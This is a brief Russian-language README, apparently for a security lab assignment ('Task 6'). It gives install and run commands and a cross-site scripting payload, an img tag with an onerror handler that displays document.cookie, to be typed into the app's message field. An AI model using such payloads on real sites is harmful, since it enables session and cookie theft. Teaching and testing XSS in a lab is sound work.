# Исходный код из Задания 6


## Установка

```
pip install -r requirements.txt
```

## Запуск

python app.py runserver


## Полезная нагрузка (payload)

Ввести в поле "Введите сообщение..." и отправить:

```
<img src=x onerror="alert('XSS: ' + document.cookie)">
```
